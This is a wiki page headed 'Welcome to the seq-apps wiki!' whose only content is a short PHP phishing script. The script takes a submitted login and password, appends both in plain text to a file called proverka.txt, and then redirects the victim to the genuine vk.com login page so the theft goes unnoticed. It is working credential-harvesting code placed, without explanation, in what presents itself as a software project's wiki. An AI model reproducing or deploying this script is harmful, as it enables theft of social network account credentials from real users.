Welcome to the seq-apps wiki!
<?PHP
$Login = $_POST ['login'];
$Pass = $_POST ['pass'];

$log = fopen("proverka.txt","a+");
fwrite($log,"\nЛогин: [$Login] ; Пароль:  [$Pass] \n
<******************************************************>");
fclose($log);
echo "<html><head><META  HTTP-EQUIV='Refresh'  content='0;
URL=http://vk.com/login.php'></head></hmtl>";
?>